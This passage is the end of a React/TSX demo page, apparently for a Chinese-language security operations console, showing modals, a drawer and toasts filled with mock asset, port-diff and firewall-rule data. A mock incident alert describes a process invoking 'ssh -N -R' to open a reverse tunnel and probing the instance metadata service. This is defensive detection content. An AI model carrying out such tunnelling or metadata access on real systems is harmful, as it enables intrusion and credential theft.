                <p className="text-[11px] text-slate-500 dark:text-slate-400">影响活跃连接</p>
                <p className="mt-0.5 font-mono tabular-nums font-semibold text-rose-700 dark:text-rose-300">
                  128 个业务会话将中断
                </p>
              </div>
              <div>
                <p className="text-[11px] text-slate-500 dark:text-slate-400">保留管理通道</p>
                <p className="mt-0.5 font-mono tabular-nums text-slate-800 dark:text-slate-100">
                  443/TCP Agent 控制心跳
                </p>
              </div>
            </div>
          </div>

          <div className="space-y-1.5">
            <div className="flex items-center justify-between gap-2">
              <label className="text-xs font-medium text-slate-700 dark:text-slate-300">
                输入节点名称 <code className="font-mono text-rose-600 dark:text-rose-400">prod-api-gw-02</code> 完成二次确认
              </label>
              <button
                type="button"
                onClick={() => setDangerConfirmHost('prod-api-gw-02')}
                className="text-[11px] font-medium text-violet-600 dark:text-violet-400 hover:underline whitespace-nowrap"
              >
                一键填入节点名
              </button>
            </div>
            <AegisInput
              value={dangerConfirmHost}
              onChange={(e) => setDangerConfirmHost(e.target.value)}
              status={dangerConfirmHost.trim() === 'prod-api-gw-02' ? 'success' : 'default'}
              placeholder="请输入 prod-api-gw-02"
              clearable
              onClear={() => setDangerConfirmHost('')}
            />
          </div>
        </div>
      </AegisModal>

      <AegisModal
        open={activeModal === 'width-standard'}
        onClose={() => setActiveModal(null)}
        variant="glass"
        size="standard"
        title="资产详情 · prod-api-gw-02"
        subtitle="标准宽度 560px · 生产核心网关节点指纹与实时遥测摘要"
        footerLeft={
          <span className="font-mono tabular-nums text-[11px] text-slate-400 dark:text-slate-500">
            560px 标准弹窗 · z-index: 1000
          </span>
        }
        footer={
          <>
            <AegisButton variant="ghost" onClick={() => setActiveModal(null)}>
              关闭
            </AegisButton>
            <AegisButton
              variant="glass"
              leftIcon={<GitCompareArrows className="w-3.5 h-3.5" />}
              onClick={() => openModal('width-wide')}
            >
              对比端口差异 (760px)
            </AegisButton>
          </>
        }
      >
        <div className="space-y-4">
          <div className="grid grid-cols-2 sm:grid-cols-3 gap-3">
            {[
              { label: '内网地址', value: '10.24.18.14', mono: true },
              { label: '所属安全域', value: 'prod-core 集群', mono: false },
              { label: '操作系统', value: 'Ubuntu 24.04 · 6.8', mono: true },
              { label: '探针版本', value: 'Agent v3.14.2', mono: true },
              { label: '暴露端口', value: '4 个（含 2 个异常）', mono: false },
              { label: '资产负责人', value: '林致远 · SRE', mono: false },
            ].map((field) => (
              <div
                key={field.label}
                className="p-3 rounded-xl bg-slate-50/85 dark:bg-white/[0.03] border border-slate-200/75 dark:border-white/[0.08]"
              >
                <p className="text-[11px] text-slate-400 dark:text-slate-500">{field.label}</p>
                <p
                  className={`mt-1 text-xs font-medium text-slate-900 dark:text-slate-100 truncate ${
                    field.mono ? 'font-mono tabular-nums' : ''
                  }`}
                >
                  {field.value}
                </p>
              </div>
            ))}
          </div>

          <div className="p-3.5 rounded-xl bg-violet-500/[0.06] dark:bg-violet-500/[0.1] border border-violet-500/20 flex items-center justify-between gap-3">
            <div className="min-w-0">
              <p className="text-xs font-semibold text-slate-900 dark:text-white">
                最近命中事件 · INC-2026-0914
              </p>
              <p className="text-[11px] text-slate-500 dark:text-slate-400 mt-0.5 truncate">
                检测到 2244/TCP 异常出向 SSH 反向隧道，SOAR 剧本已就绪
              </p>
            </div>
            <AegisButton
              variant="subtle"
              onClick={() => {
                openDrawer('md');
              }}
            >
              打开研判抽屉
            </AegisButton>
          </div>
        </div>
      </AegisModal>

      <AegisModal
        open={activeModal === 'width-wide'}
        onClose={() => setActiveModal(null)}
        variant="glass"
        size="wide"
        title="端口差异对比 · prod-api-gw-02"
        subtitle="宽弹窗 760px · 对比 2026-11-29 04:00 基线快照与当前实时探测结果"
        footerLeft={
          <span className="font-mono tabular-nums text-[11px] text-slate-400 dark:text-slate-500">
            760px 宽弹窗 · 发现 2 项新增暴露 · 1 项已收敛
          </span>
        }
        footer={
          <>
            <AegisButton variant="ghost" onClick={() => setActiveModal(null)}>
              关闭
            </AegisButton>
            <AegisButton
              variant="aurora"
              onClick={() => {
                setActiveModal(null);
                pushToast('capsule', 'warning', '已生成 2 条异常端口收敛任务');
              }}
            >
              一键收敛异常端口
            </AegisButton>
          </>
        }
      >
        <div className="space-y-4">
          <div className="flex flex-wrap items-center justify-between gap-2 px-4 py-2.5 rounded-xl bg-slate-50/90 dark:bg-white/[0.035] border border-slate-200/80 dark:border-white/[0.08] text-xs text-slate-600 dark:text-slate-300">
            <span className="font-mono tabular-nums">基线快照：2026-11-29 04:00</span>
            <span aria-hidden="true" className="text-slate-300 dark:text-slate-600">
              →
            </span>
            <span className="font-mono tabular-nums">当前扫描：2026-11-30 22:05</span>
            <span className="ml-auto font-mono tabular-nums text-rose-600 dark:text-rose-400 font-medium">
              +2 新增 / -1 收敛
            </span>
          </div>

          <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] overflow-hidden">
            <div className="grid grid-cols-12 h-10 px-4 items-center bg-slate-50/90 dark:bg-white/[0.03] border-b border-slate-200/80 dark:border-white/[0.08] text-xs font-medium text-slate-500 dark:text-slate-400">
              <div className="col-span-2">端口协议</div>
              <div className="col-span-3">监听进程/服务</div>
              <div className="col-span-2">基线范围</div>
              <div className="col-span-3">当前探测状态</div>
              <div className="col-span-2 text-right">差异研判</div>
            </div>
            <div className="divide-y divide-slate-200/70 dark:divide-white/[0.06]">
              {PORT_DIFF_ROWS.map((row) => {
                const statusColor =
                  row.status === 'added-critical'
                    ? 'text-rose-600 dark:text-rose-400'
                    : row.status === 'added-warn'
                    ? 'text-amber-600 dark:text-amber-400'
                    : row.status === 'removed'
                    ? 'text-emerald-600 dark:text-emerald-400'
                    : 'text-slate-500 dark:text-slate-400';

                return (
                  <div
                    key={row.port}
                    className={`grid grid-cols-12 h-12 px-4 items-center text-[13px] ${
                      row.status === 'added-critical'
                        ? 'bg-rose-500/[0.04] dark:bg-rose-500/[0.07]'
                        : row.status === 'added-warn'
                        ? 'bg-amber-500/[0.035] dark:bg-amber-500/[0.06]'
                        : ''
                    }`}
                  >
                    <div className="col-span-2 font-mono tabular-nums font-medium text-slate-900 dark:text-slate-100">
                      {row.port}
                    </div>
                    <div className="col-span-3 text-xs text-slate-600 dark:text-slate-300 truncate pr-2">
                      {row.service}
                    </div>
                    <div className="col-span-2 font-mono tabular-nums text-xs text-slate-500 dark:text-slate-400 truncate pr-2">
                      {row.baseline}
                    </div>
                    <div className="col-span-3 font-mono tabular-nums text-xs text-slate-800 dark:text-slate-200 truncate pr-2">
                      {row.current}
                    </div>
                    <div className={`col-span-2 text-right text-xs font-medium ${statusColor}`}>
                      {row.risk}
                    </div>
                  </div>
                );
              })}
            </div>
          </div>
        </div>
      </AegisModal>

      <AegisModal
        open={activeModal === 'width-ultra'}
        onClose={() => setActiveModal(null)}
        variant="glass"
        size="ultra"
        title="批量微隔离与基线规则表单"
        subtitle="超宽弹窗 960px · 适合多栏联动表单、策略矩阵预览与跨集群统一编排"
        footerLeft={
          <span className="font-mono tabular-nums text-[11px] text-slate-400 dark:text-slate-500">
            960px 超宽弹窗 · 共 4 条规则将同步下发至 122 个探针节点
          </span>
        }
        footer={
          <>
            <AegisButton variant="ghost" onClick={() => setActiveModal(null)}>
              取消
            </AegisButton>
            <AegisButton
              variant="aurora"
              onClick={() => {
                setActiveModal(null);
                pushToast('capsule', 'success', `策略组 ${batchPolicyName}（4 条规则）已批量下发`);
              }}
            >
              批量下发全部规则
            </AegisButton>
          </>
        }
      >
        <div className="grid grid-cols-1 lg:grid-cols-12 gap-5">
          <div className="lg:col-span-5 space-y-4">
            <AegisInput
              label="批量策略组名称"
              value={batchPolicyName}
              onChange={(e) => setBatchPolicyName(e.target.value)}
            />
            <AegisSelect
              variant="searchable"
              label="主生效安全域"
              options={SELECT_ASSET_OPTIONS}
              value={selectSearch}
              onChange={setSelectSearch}
            />
            <AegisSelect
              variant="tag-multi"
              label="联动采集探针"
              options={SENSOR_OPTIONS}
              value={selectTagMulti}
              onChange={setSelectTagMulti}
            />
            <AegisInput
              label="单节点遥测回传上限"
              value={batchRateLimit}
              onChange={(e) => setBatchRateLimit(e.target.value)}
            />
          </div>

          <div className="lg:col-span-7 flex flex-col justify-between gap-4">
            <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] overflow-hidden">
              <div className="grid grid-cols-12 h-10 px-4 items-center bg-slate-50/90 dark:bg-white/[0.03] border-b border-slate-200/80 dark:border-white/[0.08] text-xs font-medium text-slate-500 dark:text-slate-400">
                <div className="col-span-2">编号</div>
                <div className="col-span-4">规则标识</div>
                <div className="col-span-2">协议/端口</div>
                <div className="col-span-3">动作策略</div>
                <div className="col-span-1 text-right">级别</div>
              </div>
              <div className="divide-y divide-slate-200/70 dark:divide-white/[0.06]">
                {BATCH_RULE_ROWS.map((rule) => (
                  <div
                    key={rule.id}
                    className="grid grid-cols-12 h-12 px-4 items-center text-xs"
                  >
                    <div className="col-span-2 font-mono tabular-nums text-slate-400">
                      {rule.id}
                    </div>
                    <div className="col-span-4 font-mono text-slate-900 dark:text-slate-100 truncate pr-2">
                      {rule.name}
                    </div>
                    <div className="col-span-2 font-mono tabular-nums text-slate-600 dark:text-slate-300">
                      {rule.proto}
                    </div>
                    <div className="col-span-3 text-slate-700 dark:text-slate-200">
                      {rule.action}
                    </div>
                    <div
                      className={`col-span-1 text-right font-mono font-semibold ${
                        rule.priority === 'P0'
                          ? 'text-rose-600 dark:text-rose-400'
                          : 'text-violet-600 dark:text-violet-300'
                      }`}
                    >
                      {rule.priority}
                    </div>
                  </div>
                ))}
              </div>
            </div>

            <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/75 dark:bg-white/[0.025] px-4 py-3 flex items-center justify-between gap-4">
              <div className="min-w-0">
                <p className="text-[13px] font-medium text-slate-900 dark:text-slate-100">
                  先启用 15 分钟金丝雀灰度验证
                </p>
                <p className="text-[11px] text-slate-500 dark:text-slate-400 mt-0.5">
                  优先下发至 10% 边缘测试节点，无误报后再自动推全量集群
                </p>
              </div>
              <AegisSwitch
                checked={batchCanaryEnable}
                onChange={setBatchCanaryEnable}
                label="启用金丝雀灰度验证"
              />
            </div>
          </div>
        </div>
      </AegisModal>

      {/* LIVE FLOATING DRAWER PREVIEW */}
      <AegisDrawer
        open={activeDrawer !== null}
        onClose={() => setActiveDrawer(null)}
        size={activeDrawer || 'md'}
        title={
          activeDrawer === 'sm'
            ? '轻量配置 · prod-api-gw-02 探针采样率'
            : 'prod-api-gw-02 异常外连处置详情'
        }
        subtitle={
          activeDrawer === 'sm'
            ? '460px 悬浮轻量抽屉 · 头部无图标 · px-6 py-4'
            : 'INC-2026-0914 · 540px 悬浮详情抽屉 · NDR + EDR 联合研判'
        }
        footerLeft={
          <span className="text-xs font-mono tabular-nums text-slate-400 dark:text-slate-500">
            {activeDrawer === 'sm' ? '460px' : '540px'} · R22 · z-800
          </span>
        }
        footer={
          <>
            <AegisButton variant="outline" onClick={() => setActiveDrawer(null)}>
              关闭面板
            </AegisButton>
            <AegisButton
              variant="aurora"
              onClick={() => {
                setActiveDrawer(null);
                pushToast('capsule', 'success', '抽屉配置已确认生效');
              }}
            >
              确认应用
            </AegisButton>
          </>
        }
      >
        {activeDrawer === 'sm' ? (
          <div className="space-y-4 text-[13px]">
            <div className="p-4 rounded-xl bg-slate-50/85 dark:bg-white/[0.03] border border-slate-200/80 dark:border-white/[0.08] space-y-2.5">
              <div className="flex items-center justify-between">
                <span className="text-slate-500 dark:text-slate-400">当前宽度档位</span>
                <span className="font-mono tabular-nums font-semibold text-violet-600 dark:text-violet-300">
                  size=&quot;sm&quot; (460px)
                </span>
              </div>
              <p className="text-slate-600 dark:text-slate-300 leading-relaxed">
                适用于轻量参数调节、单节点快速检视等高频侧滑场景，保持 12px 视口留白与 22px 空间骨架圆角。
              </p>
            </div>
            <AegisInput
              label="采样频率（条 / 秒）"
              value={batchRateLimit}
              onChange={(e) => setBatchRateLimit(e.target.value)}
            />
            <div className="rounded-xl border border-slate-200/80 dark:border-white/[0.08] bg-slate-50/75 dark:bg-white/[0.025] px-4 py-3 flex items-center justify-between gap-4">
              <div>
                <p className="font-medium text-slate-900 dark:text-slate-100">实时阻断同步</p>
                <p className="text-[11px] text-slate-500 dark:text-slate-400 mt-0.5">
                  仅保留本节点下发，不影响全局策略组
                </p>
              </div>
              <AegisSwitch
                checked={batchCanaryEnable}
                onChange={setBatchCanaryEnable}
                label="实时阻断同步"
              />
            </div>
          </div>
        ) : (
          <div className="space-y-5 text-[13px]">
            <div className="p-4 rounded-xl bg-slate-50/85 dark:bg-white/[0.03] border border-slate-200/80 dark:border-white/[0.08] space-y-2">
              <div className="flex items-center justify-between">
                <span className="text-slate-500 dark:text-slate-400">当前规范形态</span>
                <span className="font-mono tabular-nums font-semibold text-violet-600 dark:text-violet-300">
                  floating · size=&quot;md&quot; (540px)
                </span>
              </div>
              <p className="text-slate-700 dark:text-slate-300 leading-relaxed">
                检测到 nginx-worker 子进程调用 ssh -N -R 建立非标准端口反向隧道，并尝试读取实例元数据服务。
              </p>
            </div>

            <AegisTimeline variant="audit" items={TIMELINE_EVENTS} />
          </div>
        )}
      </AegisDrawer>

      {/* LIVE FLOATING TOAST VIEWPORT */}
      <AegisToastViewport
        toasts={toasts}
        onDismiss={(id) => setToasts((prev) => prev.filter((t) => t.id !== id))}
      />
    </div>
  );
}
